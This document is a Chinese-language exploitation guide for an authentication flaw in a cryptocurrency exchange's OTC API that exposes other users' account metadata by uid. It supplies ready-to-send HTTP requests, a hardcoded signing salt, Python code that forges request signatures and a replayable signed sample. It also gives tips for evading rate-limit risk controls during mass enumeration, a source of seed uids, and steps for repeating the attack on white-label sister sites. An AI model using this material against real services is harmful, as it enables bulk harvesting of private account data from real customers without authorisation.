# 交易所 OTC 网关 /otc/person_home_page 处理器级鉴权缺失 → 按 uid 枚举账户元数据

> 同一后端 handler 在多入口复用：`/fe-otc-api/otc/person_home_page`（PC 网关）与
> `/otc/person_home_page`（App 网关 otcappapi）。两条入口均**不校验登录态**，
> 只要参数/签名格式正确就按 uid 返回他人 OTC 资料。

## 0. 泄露字段（全部非公开展示项）

`otcNickName`、`registerTime`、`lastLoginTime`、`authLevel`(KYC 等级)、
`emailBindingStatus`、`mobileAuthStatus`、`identity`、`loginStatus`、
`completeOrders`、`trustScore`
→ 可批量按 uid 枚举，构成登录态/数据面访问控制缺陷；不含余额、手机号明文、会话。

## 1. 前置条件

- 无需账号 / token / Cookie。
- PC 入口：`POST /fe-otc-api/otc/person_home_page`，JSON body 至少含 `uid`
  （部分环境加 `exchange-client: pc`、`uaTime`）。
- App 入口：`POST /otc/person_home_page`，body 必须含
  `uid` + `time`(毫秒字符串) + `sign`，签名在"参数层"而非"身份层"：
  盐是硬编码在客户端里的固定串（实测 `jiaoyisuo@2017`），
  算法为 `sign = md5(按 key 排序后逐项拼接 key+value（无分隔符）+ 盐)`，
  小写 32 位 hex。**能算 sign ≠ 有身份**，它只证明请求来自该 App 协议。
- 已知一份可用的签名样本（可直接重放验证参数层是否放行）：
  `{"uid":35516152,"time":"1795003528155","sign":"f2c88ce808da1166e29b17a0bb5fa281"}`

## 2. 复现请求

```http
POST /otc/person_home_page HTTP/1.1
Host: otcappapi.<target>
Content-Type: application/json;charset=utf-8
Content-Length: <n>

{"uid":<他人uid>,"time":"<毫秒时间戳字符串>","sign":"<md5 计算值>"}
```

```http
POST /fe-otc-api/otc/person_home_page HTTP/1.1
Host: <target>
Content-Type: application/json
exchange-client: pc

{"uid":<他人uid>,"uaTime":"YYYY-MM-DD HH:mm:ss"}
```

自算 sign（Python，key 排序 + 无分隔拼接 + 盐）：

```python
import hashlib
SALT = "jiaoyisuo@2017"          # 来自客户端硬编码，换目标需重新从 APK/web JS 提取
def sign(p: dict) -> str:
    s = "".join(f"{k}{p[k]}" for k in sorted(p))
    return hashlib.md5((s + SALT).encode()).hexdigest()

body = {"uid": 35516152, "time": "1795003528155"}
body["sign"] = sign(body)
```

## 3. 判据

| 响应 | 含义 |
|---|---|
| `{"code":0,"msg":"Success","data":{...}}` | 成功读到该 uid 的 OTC 资料（成立） |
| `{"code":5,"msg":"Parameter error"}` | 该 uid 无 OTC 账户 / 未开通（**用户存在性 oracle**：code 0 vs code 5） |
| `{"code":10002,"msg":"Not logged in"}` | 该接口有登录校验（此面不成立，换接口） |
| `{"code":500,"message":"签名错误"}` | sign/time 算错（App 入口） |

对照实验（排除"参数被忽略"）：同面其他读接口（`/otc/person_relationship`、
`/otc/user_contacts`、`/otc/v4/wanted_detail`）无 token 返回 `code:10002 Not logged in`，
而 `person_home_page` 返回 code 0 —— 说明是本 handler 缺鉴权，不是整站无鉴权。

## 4. 边界与常见失败原因

- 只泄露账户元数据：换不到会话、余额、资金流水、手机号明文；uid 为 long 解析，无 SQL 注入。
- uid 可传字符串（`"35516152"`）同样成功；租户参数（companyId）不同结果相同 → 无租户隔离。
- uid 不存在常返回 `code:5` 而非 10001/10002，容易被误判为"参数错误=无漏洞"，
  必须先拿一个已知存在的 uid 打出 code 0 作基线。
- App 入口算 sign 时 `time` 是**毫秒字符串**；用秒或漏字段都会返回签名错误。
- 大面积顺序枚举会命中风控：建议 6 线程、0.3s 间隔、失败退避；PC 入口实测命中率约 3.8%
  （uid 段里大量未开通 OTC 的用户），App 入口同样存在未开通 uid。
- uid 种子：无鉴权排行榜类接口（如 `/fe-increment-api/v2/noToken/co/bonus/allRanking`）
  返回 uid + 掩码邮箱，可直接当枚举起点。

## 5. 复用要点

1) 先按 PC 入口一发确认 handler 鉴权缺失（最省事）；
2) 再试 App 网关（`otcappapi.*`、路径去掉 `/fe-otc-api` 前缀），需要从 APK/前端 JS 提签名盐；
3) 白标多品牌站上同一套 OTC 后端，换域名逐个验证即可（登录/参数语义完全一致）。